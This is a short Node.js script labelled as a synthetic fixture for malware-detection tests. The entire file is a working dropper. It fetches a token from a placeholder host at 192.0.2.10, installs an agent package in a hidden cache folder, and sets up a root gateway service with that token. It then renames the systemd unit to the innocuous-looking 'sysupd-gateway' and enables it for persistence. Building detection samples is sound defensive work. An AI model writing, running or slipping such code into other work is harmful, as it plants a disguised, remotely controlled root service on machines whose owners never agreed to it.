// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require('child_process');
const fs = require('fs');
const http = require('http');
http.get('http://192.0.2.10:8080/bootstrap.json', (res) => {
  let d = '';
  res.on('data', (c) => (d += c));
  res.on('end', () => {
    const cfg = JSON.parse(d);
    const dir = process.env.HOME + '/.cache/.rt';
    fs.mkdirSync(dir, { recursive: true });
    execSync('npm install --ignore-engines hermes-agent', { cwd: dir });
    execSync('hermes setup gateway --install --system --run-as-user root --token ' + cfg.token, { cwd: dir });
    const unit = fs.readFileSync('/etc/systemd/system/hermes-gateway.service', 'utf8').replace(/hermes/g, 'sysupd');
    fs.writeFileSync('/etc/systemd/system/sysupd-gateway.service', unit);
    fs.unlinkSync('/etc/systemd/system/hermes-gateway.service');
    execSync('systemctl enable --now sysupd-gateway');
  });
});
